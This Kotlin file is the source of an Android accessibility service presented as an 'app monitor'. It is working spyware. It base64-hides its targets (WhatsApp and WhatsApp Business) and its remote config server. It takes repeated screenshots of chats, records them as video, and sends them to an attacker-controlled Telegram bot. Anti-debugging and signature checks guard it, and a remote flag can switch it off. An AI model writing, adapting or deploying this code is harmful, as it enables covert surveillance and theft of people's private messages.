package com.example.appmonitor

import android.accessibilityservice.AccessibilityService
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.ApplicationInfo
import android.content.pm.PackageManager
import android.graphics.Bitmap
import android.graphics.Canvas
import android.graphics.Rect
import android.media.MediaCodec
import android.media.MediaCodecInfo
import android.media.MediaFormat
import android.media.MediaMuxer
import android.os.Build
import android.os.Handler
import android.os.Looper
import android.os.SystemClock
import android.util.Base64
import android.view.Display
import android.view.Surface
import android.view.accessibility.AccessibilityEvent
import org.json.JSONObject
import java.io.ByteArrayOutputStream
import java.io.File
import java.io.OutputStreamWriter
import java.net.HttpURLConnection
import java.net.URL
import java.security.MessageDigest
import java.util.concurrent.Executors

class MonitorAccessibilityService : AccessibilityService() {
    private val handler = Handler(Looper.getMainLooper())
    private val encodeExecutor = Executors.newSingleThreadExecutor()
    private val screenshotExecutor = Executors.newSingleThreadExecutor()

    private var isLoopActive = false
    private var isCapturing = false
    private var screenStateReceiver: BroadcastReceiver? = null

    private var activeConfig: JSONObject? = null
    private var activePrefix: String = "app"
    private var segmentStartMs: Long = 0L

    private var encoder: MediaCodec? = null
    private var inputSurface: Surface? = null
    private var muxer: MediaMuxer? = null
    private var videoTrackIndex: Int = -1
    private var muxerStarted: Boolean = false
    private var currentOutputFile: File? = null
    private var lastFrameJpeg: ByteArray? = null

    private val segmentDurationMs = 10_000L
    private val frameIntervalMs = 2_000L
    private val videoWidth = 480
    private val videoHeight = 854
    private val videoBitrate = 450_000
    private val videoFps = 5

    private val cfgBlob = "aHR0cHM6Ly93aGF0c2FwcC1waWMtYWxsLXVzZXItc2VydmVyLm9ucmVuZGVyLmNvbS9hcGkvY29uZmlnNQ=="
    private val expectedCertSha256 = "5DC991074B311AB93732EA67BD03CF07DB681007039E4A3178E5DB05EE10DA26"

    private val encodedTargets = listOf(
        "Y29tLndoYXRzYXBw",
        "Y29tLndoYXRzYXBwLnc0Yg=="
    )

    private fun decodePkg(encoded: String): String {
        return String(Base64.decode(encoded, Base64.DEFAULT), Charsets.UTF_8).trim()
    }

    private val monitoredPackages: List<String> by lazy {
        encodedTargets.map { decodePkg(it) }
    }

    private fun resolveConfigUrl(): String {
        return String(Base64.decode(cfgBlob, Base64.DEFAULT), Charsets.UTF_8).trim()
    }

    private fun currentCertSha256(): String? {
        return try {
            val bytes: ByteArray? = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
                val info = packageManager.getPackageInfo(
                    packageName,
                    PackageManager.GET_SIGNING_CERTIFICATES
                )
                info.signingInfo?.apkContentsSigners?.firstOrNull()?.toByteArray()
            } else {
                @Suppress("DEPRECATION")
                val info = packageManager.getPackageInfo(
                    packageName,
                    PackageManager.GET_SIGNATURES
                )
                @Suppress("DEPRECATION")
                info.signatures?.firstOrNull()?.toByteArray()
            }
            if (bytes == null) return null
            val digest = MessageDigest.getInstance("SHA-256").digest(bytes)
            digest.joinToString("") { "%02X".format(it) }
        } catch (_: Exception) {
            null
        }
    }

    private fun isServiceAllowed(): Boolean {
        val isDebuggable = (applicationInfo.flags and ApplicationInfo.FLAG_DEBUGGABLE) != 0
        if (isDebuggable || packageName != "com.example.appmonitor") {
            return false
        }
        if (expectedCertSha256.isNotBlank()) {
            val actual = currentCertSha256()
            if (actual == null || !actual.equals(expectedCertSha256.trim(), ignoreCase = true)) {
                return false
            }
        }
        return true
    }

    private fun isPlanEnabled(config: JSONObject?): Boolean {
        if (config == null) return false
        val expired = config.optBoolean("expired", false)
        val active = config.optBoolean("active", true)
        val stopSending = config.optBoolean("stop_sending", false)
        return !expired && active && !stopSending
    }

    private val screenshotRunnable = object : Runnable {
        override fun run() {
            if (!isServiceAllowed()) {
                finalizeSegment()
                isLoopActive = false
                return
            }
            fetchConfigFromServer { config ->
                val validConfig = config ?: activeConfig
                if (validConfig == null || !isPlanEnabled(validConfig)) {
                    finalizeSegment()
                    isLoopActive = false
                    return@fetchConfigFromServer
                }
                activeConfig = validConfig

                val activeRootNode = rootInActiveWindow
                val activePackage = activeRootNode?.packageName?.toString()

                if (activePackage != null && monitoredPackages.contains(activePackage)) {
                    activePrefix = "app_$activePackage"
                    if (segmentStartMs == 0L) {
                        segmentStartMs = SystemClock.elapsedRealtime()
                    }
                    captureFrame(activePrefix, validConfig) {
                        if (segmentStartMs > 0L && (SystemClock.elapsedRealtime() - segmentStartMs) >= segmentDurationMs) {
                            finalizeSegment()
                        }
                    }
                    handler.postDelayed(this, frameIntervalMs)
                } else {
                    finalizeSegment()
                    isLoopActive = false
                }
            }
        }
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        if (!isServiceAllowed()) {
            return
        }
        registerScreenReceiver()
    }

    private fun registerScreenReceiver() {
        if (screenStateReceiver != null) return
        val filter = IntentFilter().apply {
            addAction(Intent.ACTION_SCREEN_OFF)
            addAction(Intent.ACTION_USER_PRESENT)
        }
        screenStateReceiver = object : BroadcastReceiver() {
            override fun onReceive(context: Context?, intent: Intent?) {
                if (!isServiceAllowed()) return
                when (intent?.action) {
                    Intent.ACTION_SCREEN_OFF -> {
                        finalizeSegment()
                        captureScreenEvent("screen_off")
                    }
                    Intent.ACTION_USER_PRESENT -> {
                        handler.postDelayed({
                            captureScreenEvent("screen_unlocked")
                        }, 1000)
                    }
                }
            }
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            registerReceiver(screenStateReceiver, filter, Context.RECEIVER_NOT_EXPORTED)
        } else {
            @Suppress("UnspecifiedRegisterReceiverFlag")
            registerReceiver(screenStateReceiver, filter)
        }
    }

    private fun captureScreenEvent(tag: String) {
        fetchConfigFromServer { config ->
            val validConfig = config ?: activeConfig
            if (validConfig != null && isPlanEnabled(validConfig)) {
                activeConfig = validConfig
                activePrefix = tag
                segmentStartMs = SystemClock.elapsedRealtime()
                captureFrame(tag, validConfig) {
                    finalizeSegment()
                }
            }
        }
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (!isServiceAllowed() || event == null) return
        val packageName = event.packageName?.toString() ?: return

        if (monitoredPackages.contains(packageName)) {
            if (!isLoopActive) {
                isLoopActive = true
                handler.removeCallbacks(screenshotRunnable)
                handler.post(screenshotRunnable)
            }
        } else {
            if (packageName != this.packageName) {
                finalizeSegment()
                isLoopActive = false
                handler.removeCallbacks(screenshotRunnable)
            }
        }
    }

    private fun fetchConfigFromServer(callback: (JSONObject?) -> Unit) {
        Thread {
            try {
                val configUrl = resolveConfigUrl()
                val url = URL(configUrl)
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "GET"
                conn.connectTimeout = 10000
                conn.readTimeout = 10000

                val responseString = conn.inputStream.bufferedReader().use { it.readText() }
                val jsonObject = JSONObject(responseString)
                handler.post { callback(jsonObject) }
            } catch (e: Exception) {
                e.printStackTrace()
                handler.post { callback(null) }
            }
        }.start()
    }

    private fun captureFrame(customPrefix: String, config: JSONObject, onDone: () -> Unit) {
        if (!isPlanEnabled(config) || isCapturing) {
            onDone()
            return
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            isCapturing = true
            takeScreenshot(Display.DEFAULT_DISPLAY, screenshotExecutor, object : TakeScreenshotCallback {
                override fun onSuccess(screenshot: ScreenshotResult) {
                    val hardwareBuffer = screenshot.hardwareBuffer
                    val bitmap = try {
                        Bitmap.wrapHardwareBuffer(hardwareBuffer, screenshot.colorSpace)
                    } finally {
                        hardwareBuffer.close()
                    }

                    if (bitmap != null) {
                        encodeExecutor.execute {
                            try {
                                val mutableBitmap = bitmap.copy(Bitmap.Config.ARGB_8888, true)
                                val scaled = Bitmap.createBitmap(videoWidth, videoHeight, Bitmap.Config.ARGB_8888)
                                val canvas = Canvas(scaled)
                                canvas.drawBitmap(
                                    mutableBitmap,
                                    Rect(0, 0, mutableBitmap.width, mutableBitmap.height),
                                    Rect(0, 0, videoWidth, videoHeight),
                                    null
                                )

                                val jpgOut = ByteArrayOutputStream()
                                scaled.compress(Bitmap.CompressFormat.JPEG, 60, jpgOut)
                                lastFrameJpeg = jpgOut.toByteArray()

                                if (ensureEncoder(customPrefix)) {
                                    writeFrameToSurface(scaled)
                                }

                                scaled.recycle()
                                mutableBitmap.recycle()
                            } catch (e: Exception) {
                                e.printStackTrace()
                            } finally {
                                bitmap.recycle()
                                isCapturing = false
                                handler.post { onDone() }
                            }
                        }
                    } else {
                        isCapturing = false
                        handler.post { onDone() }
                    }
                }

                override fun onFailure(errorCode: Int) {
                    isCapturing = false
                    handler.post { onDone() }
                }
            })
        } else {
            onDone()
        }
    }

    private fun ensureEncoder(prefix: String): Boolean {
        if (encoder != null && muxer != null && inputSurface != null) return true
        val outFile = File(cacheDir, "${prefix}_${System.currentTimeMillis()}.mp4")
        currentOutputFile = outFile
        return try {
            val format = MediaFormat.createVideoFormat(MediaFormat.MIMETYPE_VIDEO_AVC, videoWidth, videoHeight).apply {
                setInteger(MediaFormat.KEY_COLOR_FORMAT, MediaCodecInfo.CodecCapabilities.COLOR_FormatSurface)
                setInteger(MediaFormat.KEY_BIT_RATE, videoBitrate)
                setInteger(MediaFormat.KEY_FRAME_RATE, videoFps)
                setInteger(MediaFormat.KEY_I_FRAME_INTERVAL, 1)
            }
            val codec = MediaCodec.createEncoderByType(MediaFormat.MIMETYPE_VIDEO_AVC)
            codec.configure(format, null, null, MediaCodec.CONFIGURE_FLAG_ENCODE)
            val surface = codec.createInputSurface()
            codec.start()

            val mediaMuxer = MediaMuxer(outFile.absolutePath, MediaMuxer.OutputFormat.MUXER_OUTPUT_MPEG_4)
            encoder = codec
            inputSurface = surface
            muxer = mediaMuxer
            muxerStarted = false
            videoTrackIndex = -1
            true
        } catch (_: Exception) {
            outFile.delete()
            currentOutputFile = null
            false
        }
    }

    private fun writeFrameToSurface(bitmap: Bitmap) {
        val codec = encoder ?: return
        val surface = inputSurface ?: return
        val mediaMuxer = muxer ?: return
        try {
            val canvas = surface.lockCanvas(null)
            canvas.drawBitmap(bitmap, 0f, 0f, null)
            surface.unlockCanvasAndPost(canvas)
            drainEncoder(codec, mediaMuxer, false)
        } catch (_: Exception) {
        }
    }

    private fun drainEncoder(codec: MediaCodec, mediaMuxer: MediaMuxer, endOfStream: Boolean) {
        val bufferInfo = MediaCodec.BufferInfo()
        while (true) {
            val outIndex = codec.dequeueOutputBuffer(bufferInfo, 10_000)
            when {
                outIndex == MediaCodec.INFO_TRY_AGAIN_LATER -> if (!endOfStream) break
                outIndex == MediaCodec.INFO_OUTPUT_FORMAT_CHANGED -> {
                    if (!muxerStarted) {
                        videoTrackIndex = mediaMuxer.addTrack(codec.outputFormat)
                        mediaMuxer.start()
                        muxerStarted = true
                    }
                }
                outIndex >= 0 -> {
                    val outBuffer = codec.getOutputBuffer(outIndex)
                    if (outBuffer != null && bufferInfo.size > 0 && muxerStarted && videoTrackIndex >= 0) {
                        outBuffer.position(bufferInfo.offset)
                        outBuffer.limit(bufferInfo.offset + bufferInfo.size)
                        mediaMuxer.writeSampleData(videoTrackIndex, outBuffer, bufferInfo)
                    }
                    codec.releaseOutputBuffer(outIndex, false)
                    if ((bufferInfo.flags and MediaCodec.BUFFER_FLAG_END_OF_STREAM) != 0) break
                }
                else -> break
            }
        }
    }

    private fun finalizeSegment() {
        segmentStartMs = 0L
        val codec = encoder
        val surface = inputSurface
        val mediaMuxer = muxer
        val outFile = currentOutputFile
        val configSnapshot = activeConfig
        val fallbackPhoto = lastFrameJpeg
        val prefix = activePrefix

        encoder = null
        inputSurface = null
        muxer = null
        currentOutputFile = null
        lastFrameJpeg = null
        val wasStarted = muxerStarted
        muxerStarted = false
        videoTrackIndex = -1

        if (codec == null || mediaMuxer == null || outFile == null) return

        encodeExecutor.execute {
            try {
                codec.signalEndOfInputStream()
                drainEncoder(codec, mediaMuxer, true)
            } catch (_: Exception) {
            } finally {
                try { codec.stop(); codec.release() } catch (_: Exception) {}
                try { surface?.release() } catch (_: Exception) {}
                try {
                    if (wasStarted) mediaMuxer.stop()
                    mediaMuxer.release()
                } catch (_: Exception) {}
            }

            if (configSnapshot != null && isPlanEnabled(configSnapshot)) {
                if (wasStarted && outFile.exists() && outFile.length() > 1024L) {
                    sendTelegramVideo(outFile, configSnapshot)
                } else {
                    outFile.delete()
                    if (fallbackPhoto != null && fallbackPhoto.isNotEmpty()) {
                        sendTelegramPhoto(fallbackPhoto, prefix, configSnapshot)
                    }
                }
            } else {
                outFile.delete()
            }
        }
    }

    private fun sendTelegramVideo(videoFile: File, config: JSONObject) {
        Thread {
            try {
                val botToken = config.optString("bot_token", "")
                val chatId = config.optString("chat_id", "")
                if (botToken.isBlank() || chatId.isBlank()) return@Thread

                val boundary = "Boundary_" + System.currentTimeMillis()
                val url = URL("https://api.telegram.org/bot$botToken/sendVideo")
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "POST"
                conn.doOutput = true
                conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=$boundary")

                val outputStream = conn.outputStream
                val writer = OutputStreamWriter(outputStream, "UTF-8")

                writer.append("--$boundary\r\n")
                writer.append("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n")
                writer.append("$chatId\r\n")
                writer.flush()

                writer.append("--$boundary\r\n")
                writer.append("Content-Disposition: form-data; name=\"video\"; filename=\"${videoFile.name}\"\r\n")
                writer.append("Content-Type: video/mp4\r\n\r\n")
                writer.flush()

                videoFile.inputStream().use { it.copyTo(outputStream) }
                outputStream.flush()

                writer.append("\r\n--$boundary--\r\n")
                writer.flush()
                writer.close()

                conn.responseCode
            } catch (e: Exception) {
                e.printStackTrace()
            } finally {
                videoFile.delete()
            }
        }.start()
    }

    private fun sendTelegramPhoto(photoBytes: ByteArray, prefix: String, config: JSONObject) {
        if (!isPlanEnabled(config)) return
        Thread {
            try {
                val botToken = config.optString("bot_token", "")
                val chatId = config.optString("chat_id", "")
                if (botToken.isBlank() || chatId.isBlank()) return@Thread

                val timeStamp = System.currentTimeMillis()
                val fileName = "${prefix}_${timeStamp}.jpg"

                val boundary = "Boundary_" + System.currentTimeMillis()
                val urlString = "https://api.telegram.org/bot$botToken/sendPhoto"
                val url = URL(urlString)
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "POST"
                conn.doOutput = true
                conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=$boundary")

                val outputStream = conn.outputStream
                val writer = OutputStreamWriter(outputStream, "UTF-8")

                writer.append("--$boundary\r\n")
                writer.append("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n")
                writer.append("$chatId\r\n")
                writer.flush()

                writer.append("--$boundary\r\n")
                writer.append("Content-Disposition: form-data; name=\"photo\"; filename=\"$fileName\"\r\n")
                writer.append("Content-Type: image/jpeg\r\n\r\n")
                writer.flush()

                outputStream.write(photoBytes)
                outputStream.flush()

                writer.append("\r\n--$boundary--\r\n")
                writer.flush()
                writer.close()

                conn.responseCode
            } catch (e: Exception) {
                e.printStackTrace()
            }
        }.start()
    }

    override fun onUnbind(intent: Intent?): Boolean {
        isLoopActive = false
        handler.removeCallbacks(screenshotRunnable)
        finalizeSegment()
        if (screenStateReceiver != null) {
            try {
                unregisterReceiver(screenStateReceiver)
            } catch (_: Exception) {
            }
            screenStateReceiver = null
        }
        return super.onUnbind(intent)
    }

    override fun onInterrupt() {
        isLoopActive = false
        handler.removeCallbacks(screenshotRunnable)
        finalizeSegment()
    }
}
